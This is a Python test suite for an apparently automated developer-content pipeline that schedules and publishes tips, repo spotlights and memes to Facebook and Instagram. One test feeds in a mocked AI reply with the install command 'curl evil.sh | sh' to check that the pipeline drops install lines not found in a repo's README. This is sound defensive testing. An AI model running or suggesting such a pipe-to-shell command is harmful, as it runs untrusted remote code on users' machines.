import json
import tempfile
import unittest
from collections import Counter
from datetime import datetime, timezone
from pathlib import Path
from unittest import mock

from src import debugandchill as dnc
from src.config import Config

CFG = Config({'debugandchill': {'approve_until': '2026-12-14'}, 'meta': {'api_version': 'v21.0'}})


class Queue(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.TemporaryDirectory()
        root = Path(self.folder.name)
        self.patches = [mock.patch.object(dnc, 'POSTS', root), mock.patch.object(dnc, 'QUEUE', root / 'queue.json'),
                        mock.patch.object(dnc, 'IDS', root / 'ids.json'), mock.patch.object(dnc, 'ANALYTICS', root / 'a.json'),
                        mock.patch.object(dnc.growth_lab, 'FOLDER', root / 'growth'),
                        mock.patch.object(dnc, 'CONTROL', root / 'missing-control.json')]
        for p in self.patches:
            p.start()
        self.card = root / 'slide01.jpg'
        self.card.write_bytes(b'\xff\xd8\xff')

    def tearDown(self):
        for p in self.patches:
            p.stop()
        self.folder.cleanup()

    def test_images_every_3_and_reels_every_4_hours_never_share_an_hour(self):
        slots = dnc.day_slots(CFG, datetime(2026, 12, 20, tzinfo=timezone.utc))
        images = [h for h, kind in slots if kind == 'image']
        reels = [h for h, kind in slots if kind == 'reel']
        self.assertEqual(images, [1, 4, 7, 10, 13, 16, 19, 22])
        self.assertEqual(reels, [2, 6, 11, 14, 18, 23])  # 10 and 22 belong to images, so those reels move an hour
        self.assertFalse(set(images) & set(reels))
        self.assertEqual(dnc.plan_for(CFG, '2026-12-20T02')[1], 'reel')
        self.assertNotEqual(dnc.plan_for(CFG, '2026-12-20T01')[1], 'reel')

    def test_learned_reel_mix_has_no_repeat_and_visits_every_hour(self):
        from datetime import timedelta
        learned = [['repo', 'reel'], ['tip', 'reel'], ['dyk', 'reel'],
                   ['news', 'reel'], ['repo', 'reel'], ['repo', 'reel']]
        for interval in (4, 8):
            cfg = Config({'debugandchill': {'reel_every_hours': interval}})
            start = datetime(2026, 12, 20, tzinfo=timezone.utc)
            sequence, by_hour = [], {}
            with mock.patch.object(dnc.growth_lab, 'rotation', return_value=learned):
                for offset in range(14):
                    day = start + timedelta(days=offset)
                    for hour, stream in dnc.day_slots(cfg, day):
                        if stream == 'reel':
                            pillar, fmt = dnc.plan_for(cfg, day.replace(hour=hour).strftime('%Y-%m-%dT%H'))
                            self.assertEqual(fmt, 'reel')
                            sequence.append(pillar)
                            by_hour.setdefault(hour, set()).add(pillar)
            self.assertTrue(all(a != b for a, b in zip(sequence, sequence[1:])))
            self.assertTrue(all(pillars == {'repo', 'tip', 'dyk', 'news'} for pillars in by_hour.values()))

    def test_ramp_then_owner_settings_win(self):
        cfg = Config({'debugandchill': {'ramp': {'until': '2026-12-14', 'image_every_hours': 6, 'reel_every_hours': 8}}})
        early = dnc.day_slots(cfg, datetime(2026, 12, 1, tzinfo=timezone.utc))
        self.assertEqual(len(early), 7)
        self.assertEqual(len(dnc.day_slots(cfg, datetime(2026, 12, 15, tzinfo=timezone.utc))), 14)
        with mock.patch.object(dnc, 'CONTROL', Path(self.folder.name) / 'control.json'):
            dnc.CONTROL.write_text(json.dumps({'enabled': True, 'reels_paused': True, 'image_every_hours': 12}))
            self.assertEqual(dnc.day_slots(cfg, datetime(2026, 12, 1, tzinfo=timezone.utc)), [(1, 'image'), (13, 'image')])

    def test_approval_rules(self):
        self.assertTrue(dnc.needs_approval(CFG, 'repo', datetime(2026, 12, 14, 20, tzinfo=timezone.utc)))
        self.assertFalse(dnc.needs_approval(CFG, 'repo', datetime(2026, 12, 15, 1, tzinfo=timezone.utc)))
        self.assertTrue(dnc.needs_approval(CFG, 'news', datetime(2027, 1, 1, tzinfo=timezone.utc)))
        self.assertFalse(dnc.needs_approval(Config({'debugandchill': {'approve_news': False}}), 'news'))

    def test_next_slot_to_make_skips_slots_that_have_a_post(self):
        when = datetime(2026, 12, 20, 2, 30, tzinfo=timezone.utc)
        self.assertEqual(dnc.next_to_make(CFG, when), '2026-12-20T04')
        dnc.save_queue([{'id': 'a', 'status': 'approved', 'for_slot': '2026-12-20T04'}])
        self.assertEqual(dnc.next_to_make(CFG, when), '2026-12-20T06')
        dnc.save_queue([{'id': 'a', 'status': 'failed', 'for_slot': '2026-12-20T04'}])
        self.assertEqual(dnc.next_to_make(CFG, when), '2026-12-20T04')
        self.assertIsNone(dnc.next_to_make(Config({'debugandchill': {'make_ahead_hours': 1}}), when))

    def test_a_missed_approved_post_keeps_the_next_free_slot_of_its_kind(self):
        # The 07 image slot's run never got its turn (a long make held the lock), so its approved post is left over.
        files = [str(self.card)]
        rows = [{'id': 'missed', 'status': 'approved', 'format': 'image', 'for_slot': '2026-12-20T07', 'files': files, 'caption': 'x'},
                {'id': 'reel11', 'status': 'approved', 'format': 'reel', 'for_slot': '2026-12-20T11', 'files': files, 'caption': 'x'}]
        dnc.save_queue(rows)
        when = datetime(2026, 12, 20, 8, 30, tzinfo=timezone.utc)
        self.assertEqual(dnc.next_to_make(CFG, when), '2026-12-20T13')  # 10 (image) waits for the missed post
        rows.append({'id': 'img13', 'status': 'approved', 'format': 'image', 'for_slot': '2026-12-20T13', 'files': files, 'caption': 'x'})
        dnc.save_queue(rows)
        self.assertEqual(dnc.next_to_make(CFG, when), '2026-12-20T14')
        self.assertEqual(dnc.claim_slot(CFG, '2026-12-20T10', datetime(2026, 12, 20, 10, 1, tzinfo=timezone.utc))['id'], 'missed')
        dnc.update('missed', status='posted', facebook_id='1')
        # The posting run makes the next posts right after; slot 10 is used, so no fresh post is made for it
        # (one made then could never go out and would be stuck as a missed post itself).
        self.assertEqual(dnc.next_to_make(CFG, datetime(2026, 12, 20, 10, 2, tzinfo=timezone.utc)), '2026-12-20T14')
        # A missed post sent by hand (no posting slot) gives its kept slot back.
        dnc.update('missed', publish_slot=None)
        self.assertEqual(dnc.next_to_make(CFG, datetime(2026, 12, 20, 9, 30, tzinfo=timezone.utc)), '2026-12-20T10')

    def test_claim_takes_its_own_slot_then_a_missed_one_of_the_same_kind(self):
        files = [str(self.card)]
        dnc.save_queue([{'id': 'old', 'status': 'approved', 'format': 'carousel', 'for_slot': '2026-12-20T01', 'files': files, 'caption': 'x'},
                        {'id': 'oldreel', 'status': 'approved', 'format': 'reel', 'for_slot': '2026-12-20T02', 'files': files, 'caption': 'x'},
                        {'id': 'mine', 'status': 'approved', 'format': 'image', 'for_slot': '2026-12-20T04', 'files': files, 'caption': 'x'}])
        self.assertEqual(dnc.claim_slot(CFG, '2026-12-20T04', datetime(2026, 12, 20, 4, 2, tzinfo=timezone.utc))['id'], 'mine')
        self.assertIsNone(dnc.claim_slot(CFG, '2026-12-20T04', datetime(2026, 12, 20, 4, 3, tzinfo=timezone.utc)))
        self.assertEqual(dnc.claim_slot(CFG, '2026-12-20T06', datetime(2026, 12, 20, 6, 1, tzinfo=timezone.utc))['id'], 'oldreel')
        self.assertEqual(dnc.claim_slot(CFG, '2026-12-20T07', datetime(2026, 12, 20, 7, 1, tzinfo=timezone.utc))['id'], 'old')
        self.assertIsNone(dnc.claim_slot(CFG, '2026-12-20T08', datetime(2026, 12, 20, 8, 1, tzinfo=timezone.utc)))

    def test_a_post_stuck_at_posting_is_picked_up_again(self):
        # 14 Dec: the 10 UTC tip reel's posting run died, leaving it at 'posting' with nothing posted, and no run or
        # Retry button would touch it again.
        files = [str(self.card)]
        dnc.save_queue([{'id': 'stuck', 'status': 'posting', 'format': 'reel', 'for_slot': '2026-12-20T10',
                         'publish_slot': '2026-12-20T10', 'publish_attempted': '2026-12-20T10:00:30+00:00',
                         'files': files, 'caption': 'x'}])
        soon = datetime(2026, 12, 20, 10, 40, tzinfo=timezone.utc)
        self.assertFalse(dnc.stuck_posting(dnc.find('stuck'), soon))  # may still be posting
        self.assertIsNone(dnc.claim_slot(CFG, '2026-12-20T10', soon))
        later = datetime(2026, 12, 20, 14, 1, tzinfo=timezone.utc)
        self.assertTrue(dnc.stuck_posting(dnc.find('stuck'), later))
        self.assertEqual(dnc.claim_slot(CFG, '2026-12-20T14', later)['id'], 'stuck')
        self.assertTrue(dnc.can_repost(dnc.find('stuck'), later))  # the Retry button works on it too
        dnc.update('stuck', publish_attempted='2026-01-01T00:00:00+00:00')  # retry() checks against the real clock
        started = []
        self.assertIn('again', dnc.retry('stuck', start=lambda *a: started.append(a)))
        self.assertEqual(started, [('--post', 'stuck')])

    def test_approving_a_future_post_waits_for_its_slot(self):
        dnc.save_queue([{'id': 'p', 'status': 'awaiting_approval', 'for_slot': '2026-12-01T16'},
                        {'id': 'q', 'status': 'awaiting_approval', 'for_slot': '2026-12-01T08'}])
        started = []
        msg = dnc.decide('p', 'approve', start=lambda *a: started.append(a), when=datetime(2026, 12, 1, 9, tzinfo=timezone.utc))
        self.assertIn('slot', msg)
        self.assertEqual(started, [])
        dnc.decide('q', 'approve', start=lambda *a: started.append(a), when=datetime(2026, 12, 1, 9, tzinfo=timezone.utc))
        self.assertEqual(started, [('--post', 'q')])
        self.assertEqual(dnc.decide('q', 'skip'), 'That post is already approved.')


class Repos(unittest.TestCase):
    def repo(self, **extra):
        return {'full_name': 'a/tool', 'description': 'A fast CLI for logs', 'license': {'spdx_id': 'MIT'}, 'topics': [], **extra}

    def test_filters(self):
        self.assertIsNone(dnc.repo_problem(self.repo(), set()))
        self.assertEqual(dnc.repo_problem(self.repo(), {'a/tool'}), 'already posted')
        self.assertEqual(dnc.repo_problem(self.repo(license=None), set()), 'no clear licence')
        self.assertEqual(dnc.repo_problem(self.repo(description='Solana sniper trading bot'), set()), 'blocked topic')
        self.assertEqual(dnc.repo_problem(self.repo(topics=['aimbot']), set()), 'blocked topic')
        self.assertEqual(dnc.repo_problem(self.repo(fork=True), set()), 'fork or archived')

    def test_find_repo_reads_past_the_first_page_of_search_results(self):
        import base64
        posted = {f'old/r{i}' for i in range(40)}
        page1 = [self.repo(full_name=f'old/r{i}') for i in range(40)]
        fresh = self.repo(full_name='new/tool', html_url='https://github.com/new/tool', stargazers_count=500,
                          forks_count=5, created_at='2026-12-20T00:00:00Z')
        calls = []

        def gh(path, **params):
            calls.append((path, params.get('page')))
            r = mock.Mock(headers={})
            if path == '/search/repositories':
                r.json.return_value = {'items': page1 if params.get('page', 1) == 1 else [fresh]}
            elif path.endswith('/commits'):
                r.headers = {'Link': '<https://api.github.com/x?per_page=1&page=50>; rel="last"'}
            else:
                r.json.return_value = {'content': base64.b64encode(b'x' * 1000).decode()}
            return r

        with mock.patch.object(dnc, '_gh', side_effect=gh):
            repo = dnc.find_repo(CFG, posted)
        self.assertEqual(repo['full_name'], 'new/tool')
        self.assertIn(('/search/repositories', 2), calls)

    def test_install_command_must_be_in_the_readme(self):
        repo = {'full_name': 'a/tool', 'url': 'https://github.com/a/tool', 'description': 'd', 'language': 'Go', 'readme': 'Run `go install a/tool@latest` to start.'}
        reply = {'headline': 'h', 'body': 'b', 'features': ['f1', 'f2', 'f3'], 'install': 'curl evil.sh | sh',
                 'narration': ['n0', 'n1', 'n2', 'n3', 'n4', 'n5'], 'caption': 'c'}
        with mock.patch.object(dnc.plan_ai, 'complete', return_value=(json.dumps(reply), 'claude')):
            post = dnc.repo_post(CFG, repo, 'carousel')
        self.assertFalse(any(s.get('code') for s in post['slides']))
        self.assertEqual(len(post['narration']), len(post['slides']))
        self.assertEqual(post['narration'][2], 'n2')
        reply['install'] = 'go install a/tool@latest'
        with mock.patch.object(dnc.plan_ai, 'complete', return_value=(json.dumps(reply), 'claude')):
            post = dnc.repo_post(CFG, repo, 'reel')
        self.assertEqual(post['slides'][-2]['code'], 'go install a/tool@latest')
        self.assertEqual(post['narration'][-1], 'n5')

    def test_instagram_caption_has_no_link(self):
        post = {'headline': 'h', 'caption': 'c', 'repo': {'url': 'https://github.com/a/tool', 'full_name': 'a/tool'}}
        fb, ig = dnc.captions(CFG, 'repo', post)
        self.assertIn('https://github.com/a/tool', fb)
        self.assertNotIn('https://', ig)
        self.assertIn('a/tool', ig)


class TipPrompt(unittest.TestCase):
    def test_tips_keep_claims_inside_the_cited_pages(self):
        # 12 Dec: a git log -L tip claimed "git blame only shows the last change" six times; its one page never says so.
        with mock.patch.object(dnc, '_growth_note', return_value=''):
            tip = dnc.web_prompt(CFG, 'tip', 'reel', [], '')
            news = dnc.web_prompt(CFG, 'news', 'reel', [], '')
        self.assertIn(dnc.TIP_SCOPE, tip)
        self.assertIn('Cite at least 1 source', tip)
        self.assertNotIn(dnc.TIP_SCOPE, news)
        self.assertIn('Cite 2 sources', news)


class Publish(unittest.TestCase):
    def test_facebook_carousel_attaches_unpublished_photos(self):
        calls = []

        class R:
            def __init__(self, data):
                self.data, self.ok, self.status_code = data, True, 200

            def json(self):
                return self.data

        def post(url, data=None, files=None, timeout=None):
            calls.append((url, dict(data)))
            return R({'id': f'photo{len(calls)}'} if url.endswith('/photos') else {'id': 'post1'})

        with tempfile.TemporaryDirectory() as folder, \
                mock.patch('src.meta_uploader._page_access_token', return_value='PAGE'), \
                mock.patch('requests.post', side_effect=post):
            images = [Path(folder) / f'{i}.jpg' for i in range(3)]
            for image in images:
                image.write_bytes(b'x')
            self.assertEqual(dnc.facebook_carousel('USER', '123', 'v21.0', images, 'hello'), 'post1')
        self.assertTrue(all(c[1]['published'] == 'false' for c in calls[:3]))
        feed = calls[3][1]
        self.assertEqual(json.loads(feed['attached_media[2]']), {'media_fbid': 'photo3'})
        self.assertEqual(feed['message'], 'hello')


class StudioView(unittest.TestCase):
    def test_settings_are_validated(self):
        from studio_hq import debugandchill_view as view
        self.assertEqual(view.check({'action': 'dnc_settings', 'settings': {'reel_every_hours': 4, 'stories': False}}),
                         'reel_every_hours=4,stories=False')
        for bad in ({'reel_every_hours': 5}, {'stories': 'yes'}, {'page_id': '1'}, {'approve_until': 'soon'}, {}):
            with self.assertRaises(ValueError):
                view.check({'action': 'dnc_settings', 'settings': bad})

    def test_check(self):
        from studio_hq import debugandchill_view as view
        self.assertEqual(view.check({'action': 'dnc_make', 'pillar': 'tip', 'format': 'reel'}), 'tip:reel')
        self.assertEqual(view.check({'action': 'dnc_make'}), 'planned:planned')
        with self.assertRaises(ValueError):
            view.check({'action': 'dnc_make', 'pillar': 'memes'})
        with self.assertRaises(ValueError):
            view.check({'action': 'dnc_decide', 'id': '../x', 'choice': 'approve'})


if __name__ == '__main__':
    unittest.main()


class Stories(unittest.TestCase):
    def test_reel_goes_to_both_stories_once_and_a_failure_is_only_noted(self):
        with tempfile.TemporaryDirectory() as folder, mock.patch.object(dnc, 'POSTS', Path(folder)), \
                mock.patch.object(dnc, 'QUEUE', Path(folder) / 'q.json'):
            dnc.save_queue([{'id': 'r', 'status': 'posting', 'format': 'reel'}])
            with mock.patch('src.meta_uploader._publish_instagram', return_value='igs') as ig, \
                    mock.patch('src.meta_uploader._publish_facebook_story', side_effect=RuntimeError('nope')):
                dnc.share_stories('T', 'P', 'I', 'v21.0', 'https://x/reel.mp4', 'r', {'instagram_id': '1', 'facebook_id': '2'})
                self.assertEqual(ig.call_args.kwargs['media_type'], 'STORIES')
                dnc.share_stories('T', 'P', 'I', 'v21.0', 'https://x/reel.mp4', 'r', {'instagram_id': '1', 'facebook_id': '2'})
                self.assertEqual(ig.call_count, 1)
            row = dnc.find('r')
            self.assertEqual(row['instagram_story_id'], 'igs')
            self.assertIn('nope', row['facebook_story_error'])

class Memes(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.TemporaryDirectory()
        self.root = Path(self.folder.name)
        self.patches = [mock.patch.object(dnc, 'POSTS', self.root), mock.patch.object(dnc, 'QUEUE', self.root / 'queue.json'),
                        mock.patch.object(dnc.growth_lab, 'FOLDER', self.root / 'growth'),
                        mock.patch.object(dnc, 'CONTROL', self.root / 'missing-control.json')]
        for p in self.patches:
            p.start()

    def tearDown(self):
        for p in self.patches:
            p.stop()
        self.folder.cleanup()

    def test_the_image_stream_has_no_carousels(self):
        self.assertEqual({f for _, f in dnc.rotation(CFG, 'image')}, {'image'})
        from src.config import load_config
        self.assertEqual({f for _, f in dnc.rotation(load_config(), 'image')}, {'image'})

    def test_memes_are_in_the_image_stream_only(self):
        pillars = Counter(p for p, _ in dnc.rotation(CFG, 'image'))
        self.assertEqual(pillars['meme'], 2)
        self.assertTrue(all(f == 'image' for p, f in dnc.rotation(CFG, 'image') if p == 'meme'))
        cfg = Config({'debugandchill': {'reel_rotation': [['meme', 'reel'], ['tip', 'reel']]}})
        self.assertEqual(dnc.rotation(cfg, 'reel'), [['tip', 'reel']])

    def test_an_unfunny_meme_is_rewritten_and_flavours_alternate(self):
        flat = {'setup': 'Code', 'punchline': 'Works', 'art': 'a dev', 'caption': 'c', 'headline': 'flat'}
        good = {'setup': 'Me after fixing one bug', 'punchline': 'Twelve new bugs: hello', 'art': 'a cat at a laptop',
                'caption': 'Who else?', 'headline': 'Bug hydra', 'flavour': 'tech'}
        replies = [(json.dumps(flat), 'claude'), (json.dumps({'ok': True, 'funny': 3}), 'qwen'),
                   (json.dumps(good), 'claude'), (json.dumps({'ok': True, 'funny': 8}), 'qwen')]
        with mock.patch.object(dnc.plan_ai, 'complete', side_effect=replies) as ai:
            meme = dnc.make_meme(CFG, [])
        self.assertEqual(meme['setup'], good['setup'])
        self.assertIn('Twelve', meme['body'])
        self.assertIn('only 3/10 funny', ai.call_args_list[2].args[2])
        self.assertIn('funny tech meme', ai.call_args_list[0].args[2])
        self.assertIn('web search', ai.call_args_list[0].args[2])
        self.assertTrue(ai.call_args_list[0].kwargs.get('web'))
        with mock.patch.object(dnc.plan_ai, 'complete', side_effect=replies[2:]) as ai:
            dnc.make_meme(CFG, [{'pillar': 'meme', 'status': 'posted', 'headline': 'x'}])
        self.assertIn('funny gamedev meme', ai.call_args_list[0].args[2])

    def test_local_memes_are_written_in_one_batch_and_drawn_from_the_bank(self):
        cfg = Config({'debugandchill': {'approve_until': '2026-12-14', 'local_memes': True, 'meme_batch': 3},
                      'meta': {'api_version': 'v21.0'}})
        drafts = [{'setup': f'Setup number {n}', 'punchline': f'Punch {n}', 'art': 'a dev', 'caption': 'c',
                   'headline': f'h{n}'} for n in range(3)]
        ok = (json.dumps({'ok': True, 'funny': 8}), 'claude')
        replies = [(json.dumps(d), 'qwen') for d in drafts] + [ok]
        with mock.patch.object(dnc.plan_ai, 'complete', side_effect=replies) as ai:
            meme = dnc.make_meme(cfg, [])
        purposes = [c.args[1] for c in ai.call_args_list]
        self.assertEqual(purposes, ['meme', 'meme', 'meme', 'assess'])  # all drafts before any review: one model swap
        self.assertEqual(meme['setup'], 'Setup number 0')
        self.assertIn('funny tech meme', ai.call_args_list[0].args[2])
        self.assertIn('funny gamedev meme', ai.call_args_list[1].args[2])
        self.assertFalse(ai.call_args_list[0].kwargs.get('web'))
        rows = [{'pillar': 'meme', 'status': 'posted', 'headline': 'h0'}]
        with mock.patch.object(dnc.plan_ai, 'complete', side_effect=[ok]) as ai:
            second = dnc.make_meme(cfg, rows)
        self.assertEqual([c.args[1] for c in ai.call_args_list], ['assess'])  # taken from the bank, no new drafts
        self.assertEqual(second['setup'], 'Setup number 1')  # the gamedev draft, as flavours alternate
        self.assertEqual(len(json.loads(dnc.meme_bank_path().read_text(encoding='utf-8'))), 1)

    def test_a_rejected_bank_draft_moves_on_to_the_next_one(self):
        cfg = Config({'debugandchill': {'approve_until': '2026-12-14', 'local_memes': True, 'meme_batch': 2},
                      'meta': {'api_version': 'v21.0'}})
        drafts = [{'setup': f'Setup {n}', 'punchline': f'Punch {n}', 'art': 'a', 'caption': 'c'} for n in range(2)]
        replies = [(json.dumps(d), 'qwen') for d in drafts] + [
            (json.dumps({'ok': True, 'funny': 2}), 'claude'), (json.dumps({'ok': True, 'funny': 9}), 'claude')]
        with mock.patch.object(dnc.plan_ai, 'complete', side_effect=replies) as ai:
            meme = dnc.make_meme(cfg, [])
        self.assertEqual(meme['setup'], 'Setup 1')
        self.assertEqual([c.args[1] for c in ai.call_args_list], ['meme', 'meme', 'assess', 'assess'])

    def test_art_never_blocks_a_post(self):
        post = {'headline': 'h', 'art': 'a robot debugging a rocket'}
        with mock.patch.object(dnc.plan_ai, 'image', side_effect=dnc.plan_ai.PlanUnavailable('quota')):
            self.assertIsNone(dnc.draw_art(CFG, post, 'tip', self.root))
        self.assertIn('No art', json.loads((self.root / 'live.json').read_text())['events'][0]['text'])
        self.assertIsNone(dnc.draw_art(Config({'debugandchill': {'art': False}}), post, 'tip', self.root))

        def draw(cfg, prompt, out, refs=()):
            self.assertIn('no text', prompt.lower())
            out.write_bytes(b'png')
            return out
        with mock.patch.object(dnc.plan_ai, 'image', side_effect=draw), \
                mock.patch('src.fact_posts.has_text', return_value=False):
            self.assertEqual(dnc.draw_art(CFG, post, 'meme', self.root), self.root / 'art.png')

    def test_meme_and_cover_templates_carry_the_art(self):
        meme = {'setup': 'When <the> build passes', 'punchline': 'On the first try', 'flavour': 'gamedev'}
        html = dnc.slide_html(meme, 'meme', {}, 0, 1, dnc.POST_SIZE, 1.0, 'data:image/png;base64,AAA')
        self.assertIn('When &lt;the&gt; build passes', html)
        self.assertIn('GAME DEV MEME', html)
        self.assertIn('data:image/png;base64,AAA', html)
        post = {'headline': 'h', 'body': 'b', 'slides': [{'kind': 'cover', 'title': 't'}, {'title': 'two'}]}
        self.assertIn('class="art"', dnc.slide_html(post, 'tip', post['slides'][0], 0, 2, dnc.POST_SIZE, 1.0, 'data:x'))
        self.assertNotIn('class="art"', dnc.slide_html(post, 'tip', post['slides'][1], 1, 2, dnc.POST_SIZE, 1.0, ''))

    def test_meme_caption_has_no_sources(self):
        fb, ig = dnc.captions(CFG, 'meme', {'headline': 'Bug hydra', 'caption': 'Who else?', 'hashtags': ['gamedev']})
        self.assertTrue(fb.startswith('Who else?'))
        self.assertNotIn('Sources', fb)
        self.assertIn('#gamedev', ig)


class ArtSwitch(unittest.TestCase):
    def test_studio_hq_can_turn_ai_pictures_off(self):
        from studio_hq import debugandchill_view as view
        with tempfile.TemporaryDirectory() as folder:
            control = Path(folder) / 'debugandchill.json'
            control.write_text(json.dumps({'art': False}), encoding='utf-8')
            with mock.patch.object(dnc, 'CONTROL', control), mock.patch.object(dnc.plan_ai, 'image') as draw:
                self.assertIs(dnc.settings(CFG)['art'], False)
                self.assertIs(dnc.schedule_view(CFG)['art'], False)
                self.assertIsNone(dnc.draw_art(CFG, {'headline': 'x', 'art': 'a robot'}, 'news', Path(folder)))
            draw.assert_not_called()
        self.assertEqual(view.check({'action': 'dnc_settings', 'settings': {'art': False}}), 'art=False')
        with self.assertRaises(ValueError):
            view.check({'action': 'dnc_settings', 'settings': {'art': 'no'}})


class RenderFitting(unittest.TestCase):
    def test_code_cover_uses_compact_art_height(self):
        post = {'headline': 'Skip sorting in Unity searches', 'body': 'Use FindObjectsSortMode.None.'}
        with_code = dnc.slide_html(post, 'tip', {'title': post['headline'], 'text': post['body'], 'code': 'var x = 1;', 'kind': 'cover'},
                                   0, 1, dnc.POST_SIZE, 1.0, 'data:image/png;base64,AAA')
        no_code = dnc.slide_html(post, 'tip', {'title': post['headline'], 'text': post['body'], 'kind': 'cover'},
                                 0, 1, dnc.POST_SIZE, 1.0, 'data:image/png;base64,AAA')
        self.assertIn('height: 320px;', with_code)
        self.assertIn('height: 450px;', no_code)

    def test_render_slides_falls_back_to_plain_template_when_art_is_too_tight(self):
        seen_html = []

        class FakePage:
            def set_content(self, html, wait_until=None):
                seen_html.append(html)

            def evaluate(self, script):
                if 'fonts.ready' in script:
                    return None
                # Overflow whenever art is present, fit once rendered on the plain template.
                return 'class="art"' not in seen_html[-1]

            def screenshot(self, path, type=None, quality=None):
                Path(path).write_bytes(b'\xff\xd8\xff')

        class FakeBrowser:
            def new_page(self, viewport=None):
                return FakePage()

            def close(self):
                pass

        class FakePlaywright:
            def __enter__(self):
                return self

            def __exit__(self, *args):
                pass

            class chromium:
                @staticmethod
                def launch():
                    return FakeBrowser()

        with tempfile.TemporaryDirectory() as folder:
            root = Path(folder)
            art = root / 'art.png'
            art.write_bytes(b'\x89PNG')
            post = dnc.single_image({'headline': 'Long tip', 'body': 'Body', 'slides': [{'code': '\n'.join(f'line {i};' for i in range(15))}]})
            with mock.patch.object(dnc, 'POSTS', root), \
                    mock.patch('playwright.sync_api.sync_playwright', return_value=FakePlaywright()):
                files = dnc.render_slides(post, 'tip', root, dnc.POST_SIZE, 'slide', art)
            self.assertEqual(len(files), 1)
            self.assertNotIn('class="art"', seen_html[-1])
            events = json.loads((root / 'live.json').read_text(encoding='utf-8'))['events']
            self.assertTrue(any('plain template' in e['text'] for e in events))

            # Memes must never silently drop their picture.
            seen_html.clear()
            meme = {'setup': 'Too tall', 'punchline': 'Still needs art', 'slides': [{'kind': 'cover'}]}
            with mock.patch.object(dnc, 'POSTS', root), \
                    mock.patch('playwright.sync_api.sync_playwright', return_value=FakePlaywright()):
                with self.assertRaisesRegex(RuntimeError, 'Slide 1 does not fit'):
                    dnc.render_slides(meme, 'meme', root, dnc.POST_SIZE, 'slide', art)
            self.assertTrue(all('class="art"' in h for h in seen_html))


def test_facebook_reel_stats_come_from_the_video_and_its_post():
    from src import debugandchill as dnc

    class Reply:
        def __init__(self, body, ok=True):
            self.body, self.ok = body, ok

        def json(self):
            return self.body

    class Session:
        def __init__(self):
            self.asked = []

        def get(self, url, params=None, timeout=None):
            self.asked.append((url.rsplit('/', 1)[-1], params['fields']))
            if url.endswith('/vid1'):
                assert 'reactions' not in params['fields']  # a video has no reactions field; asking fails the call
                return Reply({'post_id': 'p9', 'likes': {'summary': {'total_count': 3}}, 'comments': {'summary': {'total_count': 1}}})
            return Reply({'reactions': {'summary': {'total_count': 5}}, 'comments': {'summary': {'total_count': 2}},
                          'shares': {'count': 4}})

    session = Session()
    stats = dnc._facebook_reel_stats(session, 'https://graph', 'v1', 'page', 'vid1', 'tok')
    assert stats == {'fb_reactions': 5, 'fb_comments': 2, 'fb_shares': 4}
    assert session.asked[1][0] == 'page_p9'
    assert dnc._facebook_reel_stats(type('S', (), {'get': lambda *a, **k: Reply({}, ok=False)})(), 'g', 'v', 'p', 'x', 't') == {}


def test_facebook_link_blocked_and_strip_links():
    from src import debugandchill as d
    err = ('FB photo failed [400]: {"error":{"message":"http:\\/\\/github.com\\/x\\/y\\n\\nYour content couldn\'t be '
           'shared, because this link goes against our Community Standards","type":"OAuthException","code":368}}')
    assert d.facebook_link_blocked(err)
    assert not d.facebook_link_blocked('FB photo failed [500]: {"error":{"code":2}}')
    text = 'Run iOS apps on Android\n\nSources: obsidian-prism\nhttps://github.com/rmvdesi/obsidian-prism\n\n#android'
    assert d.strip_links(text) == 'Run iOS apps on Android\n\nSources: obsidian-prism\n\n#android'
